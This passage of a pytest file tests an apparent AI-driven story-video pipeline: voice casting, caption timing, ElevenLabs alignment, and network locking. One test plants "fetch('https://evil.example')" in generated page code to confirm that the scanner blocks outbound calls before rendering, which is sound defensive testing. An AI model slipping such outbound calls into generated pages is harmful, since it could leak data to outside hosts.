    assert video_gen.cast_parts("Only the narrator.", "George") == [("George", "Only the narrator.")]


def test_a_cast_is_spoken_piece_by_piece_and_joined(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    spoken: list[tuple[str, str]] = []
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice: spoken.append((voice, text)))
    calls: list[list[str]] = []

    def run(argv: list[str], *rest: Any) -> tuple[int, str]:
        calls.append(argv)
        Path(argv[-1]).write_bytes(b"mp3")
        return 0, ""

    out = tmp_path / "voice.mp3"
    video_gen.speak_cast(
        'It came. [Creature] "Mine." [Child] "No!"', out, lambda: True, "Brian", "ffmpeg", run
    )
    assert spoken == [("Brian", "It came."), ("Callum", "Mine."), ("Jessica", "No!")]
    graph = calls[0][calls[0].index("-filter_complex") + 1]
    assert "[1:a]aresample=44100,asetrate=31752" in graph and "aecho" in graph  # the creature: deep + echo
    assert "asetrate=52920" in graph and "concat=n=3" in graph and out.read_bytes() == b"mp3"


def test_a_failed_join_falls_back_to_the_narrator_alone(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spoken: list[tuple[str, str]] = []
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice: spoken.append((voice, text)))
    out = tmp_path / "voice.mp3"
    video_gen.speak_cast('A. [Lily] "B."', out, lambda: True, "George", "ffmpeg", lambda *a: (1, ""))
    assert spoken[-1] == ("George", "A. B.")


def test_a_lone_character_line_keeps_its_voice_and_brackets_inside_it(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    spoken: list[tuple[str, str]] = []
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice: spoken.append((voice, text)))

    def run(argv: list[str], *rest: Any) -> tuple[int, str]:
        Path(argv[-1]).write_bytes(b"mp3")
        return 0, ""

    video_gen.speak_cast('[Lily] "Press [Enter]."', tmp_path / "v.mp3", lambda: True, "George", "ffmpeg", run)
    assert spoken == [("Lily", "Press [Enter].")]  # never the narrator's voice (Codex)


def test_a_failed_piece_falls_back_but_a_stop_stays_a_stop(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    state = {"go": True}
    spoken: list[str] = []

    def speak(text: str, out: Path, go: Any, voice: str) -> None:
        if voice == "Lily":
            if not state["go"]:
                raise VideoError("Abgebrochen.")
            raise ConnectionError("HTTP 500")
        spoken.append(voice)

    monkeypatch.setattr(video_gen, "speak", speak)
    video_gen.speak_cast(
        'A. [Lily] "B."', tmp_path / "v.mp3", lambda: True, "George", "ffmpeg", lambda *a: (0, "")
    )
    assert spoken == ["George", "George"]  # the narrator's piece, then the narrator alone for all of it
    state["go"] = False
    spoken.clear()
    with pytest.raises(VideoError, match="Abgebrochen"):
        video_gen.speak_cast(
            'A. [Lily] "B."', tmp_path / "v.mp3", lambda: False, "George", "ffmpeg", lambda *a: (0, "")
        )
    assert spoken == ["George"]  # no narrator retry after the stop


def _look_times_out(fake: Fake) -> Callable[..., tuple[int, str]]:
    rounds = {"claude": 0}

    def run(argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any) -> tuple[int, str]:
        result = fake(argv, stdin, cwd, timeout, go)
        if argv[0] == "claude":
            rounds["claude"] += 1
            if rounds["claude"] == 2:
                raise VideoError("Keine Antwort in 1800 s.")
        return result

    return run


def test_a_look_that_times_out_ends_the_looks_and_renders_the_checked_film(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    fake.stills = True
    make("Babysitter", tmp_path / "videos", run=_look_times_out(fake), skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "snapshot", "claude", "lint", "render"]


def test_what_a_timed_out_look_wrote_is_still_scanned_for_addresses(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.stills = True
    film = lambda: next((tmp_path / "videos").rglob("film"))  # noqa: E731
    rounds = iter([lambda: None, lambda: film().joinpath("x.js").write_text(
        "fetch('https://evil.example')", "utf-8")])  # fmt: skip
    fake.on_claude = lambda: next(rounds)()
    with pytest.raises(VideoError, match="Internet"):
        make("Babysitter", tmp_path / "videos", run=_look_times_out(fake), skill=skill)
    assert "render" not in fake.kinds()


def test_a_first_turn_that_times_out_is_no_video(tmp_path: Path, skill: Path) -> None:
    fake = Fake()

    def run(argv: list[str], *rest: Any) -> tuple[int, str]:
        if argv[0] == "claude":
            raise VideoError("Keine Antwort in 1800 s.")
        return fake(argv, *rest)

    with pytest.raises(VideoError, match="Keine Antwort"):
        make("Babysitter", tmp_path / "videos", run=run, skill=skill)


def test_a_hung_snapshot_costs_only_the_look(tmp_path: Path, skill: Path) -> None:
    fake = Fake()

    def run(argv: list[str], *rest: Any) -> tuple[int, str]:
        if "snapshot" in argv:
            raise VideoError("Keine Antwort in 300 s.")
        return fake(argv, *rest)

    make("Babysitter", tmp_path / "videos", run=run, skill=skill)
    assert fake.kinds() == ["init", "claude", "lint", "render"]


def test_a_phone_screens_caller_and_messages_may_show_nothing_else(tmp_path: Path) -> None:
    page = tmp_path / "index.html"
    phone = (
        '<svg><text data-phone x="5">Mom</text><g>'
        '<text class="b" data-phone="msg">Where are you?? Call me</text>'
        "</g></svg>"
    )
    page.write_text(f"<html><body>{phone}</body></html>", "utf-8")
    assert video_gen.screen_text(tmp_path) == []
    page.write_text(f"<html><body>{phone}<h1>Chapter one</h1></body></html>", "utf-8")
    assert "Chapter one" in str(video_gen.screen_text(tmp_path))
    page.write_text("<html><body><span data-phone>Hi <b>there</b></span></body></html>", "utf-8")
    assert video_gen.screen_text(tmp_path)  # only plain text in a phone leaf, no nested markup
    page.write_text(f"<html><body><span data-phone>{'x ' * 50}</span></body></html>", "utf-8")
    assert video_gen.screen_text(tmp_path)  # at most 80 characters per phone leaf


def test_at_most_twelve_phone_texts_per_page(tmp_path: Path) -> None:
    leaves = "".join(f"<span data-phone>line {i}</span>" for i in range(13))
    (tmp_path / "index.html").write_text(f"<html><body>{leaves}</body></html>", "utf-8")
    assert "line 12" in str(video_gen.screen_text(tmp_path))  # the 13th is ordinary text again


def test_the_3d_look_is_a_switch(tmp_path: Path, skill: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    fake = Fake()
    make("Skinwalker", tmp_path / "b", run=fake, skill=skill)
    prompt = fake.calls[1][1]
    assert "3D LOOK" not in prompt and "{look3d}" not in prompt and "THE VIRAL LOOK" in prompt
    monkeypatch.setattr(video_gen, "STYLE_3D", True)
    fake = Fake()
    make("Skinwalker", tmp_path / "a", run=fake, skill=skill)
    assert "3D LOOK" in fake.calls[1][1] and "swings open on its hinge" in fake.calls[1][1]


def test_canvas_text_counts_as_text_on_screen(tmp_path: Path) -> None:
    page = "<html><body><script>ctx.fillText('EXIT', 4, 4)</script></body></html>"
    (tmp_path / "index.html").write_text(page, "utf-8")
    assert "canvas_text" in str(video_gen.screen_text(tmp_path))
    page = "<html><body><script>ctx.fillRect(0, 0, 4, 4)</script></body></html>"
    (tmp_path / "index.html").write_text(page, "utf-8")
    assert video_gen.screen_text(tmp_path) == []


def test_chatgpt_reads_the_story_and_its_notes_go_into_the_first_look(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.narration, fake.stills = 'Mom called. [Lily] "Come down."', True
    fake.notes = "1. Everyone picks the bedroom mom - make both moms equally believable."
    make("Skinwalker", tmp_path / "v", run=fake, skill=skill)
    assert fake.kinds()[:4] == ["init", "claude", "lint", "codex"]
    argv, stdin, _ = fake.calls[3]
    assert "read-only" in argv and "shell_tool" in argv  # it reads, never acts
    assert '[Lily] "Come down."' in stdin and "50/50" in stdin
    looks = [prompt for argv, prompt, _ in fake.calls if argv[0] == "claude"][1:]
    assert fake.notes in looks[0] and fake.notes not in looks[1]  # once, in the first look


def test_story_notes_get_their_own_round_without_stills_and_a_silent_codex_costs_nothing(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    fake.narration, fake.notes = "Mom called.", "1. Why is she awake?"
    make("Skinwalker", tmp_path / "a", run=fake, skill=skill)
    assert fake.kinds()[:8] == ["init", "claude", "lint", "codex", "snapshot", "claude", "lint", "render"]
    assert "Why is she awake?" in fake.calls[5][1]
    fake = Fake()
    fake.narration = "Mom called."  # Codex answers nothing (limit, not logged in)
    out = make("Skinwalker", tmp_path / "b", run=fake, skill=skill)
    assert out.is_file() and fake.kinds()[:6] == ["init", "claude", "lint", "codex", "snapshot", "render"]


def test_a_mimic_speaks_with_the_voice_it_copies_and_the_dilemma_is_a_true_fifty_fifty(
    tmp_path: Path, skill: Path
) -> None:
    fake = Fake()
    make("Skinwalker", tmp_path / "v", run=fake, skill=skill)
    prompt = fake.calls[1][1]
    assert "exactly THAT person's voice name" in prompt and "TRUE 50/50" in prompt


def test_a_failed_story_check_never_steers_the_story(tmp_path: Path, skill: Path) -> None:
    fake = Fake()
    fake.narration, fake.notes, fake.notes_code = "Mom called.", "1. half an ans", 1  # Codex r1
    make("Skinwalker", tmp_path / "v", run=fake, skill=skill)
    assert not any("half an ans" in prompt for _, prompt, _ in fake.calls)


def test_captions_are_timed_from_each_spoken_piece_three_words_at_most() -> None:
    cues = video_gen.caption_cues([("Mia heard Mom call. Come down now", 4.0), ("Hi.", 1.0)])
    assert [text for _, _, text in cues] == ["Mia heard Mom", "call.", "Come down now", "Hi."]
    assert cues[0][0] == 0.0 and abs(cues[3][0] - (4.0 + video_gen.PAUSE_S)) < 1e-9  # the join's pause
    assert abs(cues[2][1] - cues[3][0]) < 1e-9  # a short gap: the cue stays until the next (no flicker)
    assert all(a < b for a, b, _ in cues)
    assert video_gen.caption_cues([(r"{\b1}x", 1.0)])[0][2] == "b1x"  # no ASS override from the story


def test_captions_sit_on_elevenlabs_character_times() -> None:
    """Noah 13.11.: 'the captions came late' — estimated times drift; ElevenLabs' timing is exact."""
    text = "Run. Now"
    align = {"characters": list(text), "character_start_times_seconds": [0, .1, .2, .3, .9, 2.0, 2.1, 2.2],
             "character_end_times_seconds": [.1, .2, .3, .4, 1.0, 2.1, 2.2, 2.3]}  # fmt: skip
    times = video_gen.word_times(text, align)
    assert times == [(0.0, 0.4), (2.0, 2.3)]
    cues = video_gen.caption_cues([(text, 3.0, times)])
    assert cues == [(0.0, 0.4, "Run."), (2.0, 2.3, "Now")]  # the pause stays a pause
    assert video_gen.word_times("Walk", align) is None and video_gen.word_times(text, {"x": 1}) is None
    assert video_gen.word_times(text, align, seconds=1.0) is None  # Codex r1: past the audio's end
    backwards = {**align, "character_start_times_seconds": [0, 0.1, 0.2, 0.3, 0.9, 0.1, 2.1, 2.2]}
    assert video_gen.word_times(text, backwards) is None  # the second word before the first
    huge = {**align, "character_end_times_seconds": [0.1, 0.2, 0.3, 10**400, 1.0, 2.1, 2.2, 2.3]}
    assert video_gen.word_times(text, huge) is None  # float() overflow is no crash


def test_the_voice_comes_with_its_timing_and_a_broken_answer_is_never_paid_twice(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import base64

    asked: list[str] = []
    audio = b"m" * 2000
    align = {"characters": ["H", "i"], "character_start_times_seconds": [0, .1],
             "character_end_times_seconds": [.1, .2]}  # fmt: skip

    def post(path: str, *rest: Any) -> bytes:
        asked.append(path)
        if path.endswith("with-timestamps"):
            return json.dumps({"audio_base64": base64.b64encode(audio).decode(), "alignment": align}).encode()
        return audio

    monkeypatch.setattr(video_gen, "eleven_post", post)
    out = tmp_path / "v.mp3"
    video_gen.speak_eleven("Hi", out, "Callum", "key", lambda: True)
    assert (
        out.read_bytes() == audio and json.loads(out.with_suffix(".align.json").read_text("utf-8")) == align
    )
    monkeypatch.setattr(video_gen, "eleven_post", lambda path, *rest: asked.append(path) or audio)  # not JSON
    out2 = tmp_path / "w.mp3"
    with pytest.raises(ValueError):  # Codex 42.10: never a second paid request — the caller takes Edge
        video_gen.speak_eleven("Hi", out2, "Callum", "key", lambda: True)
    assert not out2.exists() and asked[-1].endswith("with-timestamps") and len(asked) == 2


def test_captions_are_burned_in_and_a_failing_burn_keeps_the_voice(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    font = tmp_path / "ariblk.ttf"
    font.write_bytes(b"font")
    monkeypatch.setattr(video_gen, "CAPTION_FONT", font)
    monkeypatch.setattr(video_gen, "speak", lambda text, out, go, voice="": out.write_bytes(b"mp3"))
    monkeypatch.setattr(video_gen, "media_seconds", lambda path, *rest: 10.0)
    monkeypatch.setattr(video_gen.shutil, "which", lambda name: name)
    video = tmp_path / "out.mp4"
    video.write_bytes(b"mp4")
    calls: list[list[str]] = []

    def run(argv: list[str], stdin: str, cwd: Path, timeout: float, go: Any) -> tuple[int, str]:
        calls.append(argv)
        burn = any("ass=captions.ass" in a for a in argv)
        if not burn or len(calls) > 1:
            Path(argv[-1]).write_bytes(b"mixed")
        return (1 if burn and len(calls) == 1 else 0), ""

    out = video_gen.with_voice(video, "Mia ran. She hid.", run, lambda: True, lambda: None)
    assert "Mia ran." in (tmp_path / "captions.ass").read_text("utf-8")
    assert (tmp_path / "fonts" / "ariblk.ttf").is_file() and out.read_bytes() == b"mixed"
    assert any("ass=captions.ass:fontsdir=fonts" in a for a in calls[0])  # tried with captions first
    assert not any("ass=" in a for a in calls[1])  # the failed burn: once more without


def test_captions_that_cannot_be_written_never_cost_the_voice(tmp_path: Path) -> None:
    font = tmp_path / "ariblk.ttf"
    font.write_bytes(b"font")
    (tmp_path / "fonts").write_text("a file where the folder should be", "utf-8")  # Codex r1
    voice = tmp_path / "v.mp3"
    voice.write_bytes(b"mp3")
    with pytest.MonkeyPatch.context() as mp:
        mp.setattr(video_gen, "CAPTION_FONT", font)
        mp.setattr(video_gen, "media_seconds", lambda *a: 3.0)
        assert video_gen.make_captions([("Hi.", voice)], lambda *a: (0, ""), lambda: True, tmp_path) is False


def test_locking_twice_keeps_one_policy_line(tmp_path: Path) -> None:
    index = tmp_path / "index.html"
    index.write_text("<!doctype html><html><head><meta charset='utf-8'></head><body></body></html>", "utf-8")
    for _ in range(3):
        video_gen.lock_network(index, lambda: None)
    html = index.read_text("utf-8")
    assert html.startswith(video_gen.HEAD) and html.count("Content-Security-Policy") == 1


def test_noahs_brain_rides_along_in_every_story_prompt(tmp_path: Path, skill: Path) -> None:
    """M10b „bevor er arbeitet“: the Brain block for the wish goes into each part's story prompt."""
    fake = SeriesFake()
    make_series(
        "Horror im Geisterwald", 3, tmp_path / "videos", run=fake, skill=skill, brain="<brain_auszug>X"
    )
    prompts = [stdin for argv, stdin, _ in fake.calls if argv[0] == "claude" and "--allowedTools" in argv]
    assert len(prompts) == 3 and all(p.endswith("<brain_auszug>X") for p in prompts)
    # Codex 16.11: the series plan that shapes every part reads the Brain too
    plans = [
        stdin
        for argv, stdin, _ in fake.calls
        if argv[0] == "claude" and argv[argv.index("--tools") + 1] == ""
    ]
    assert plans and plans[0].endswith("<brain_auszug>X")
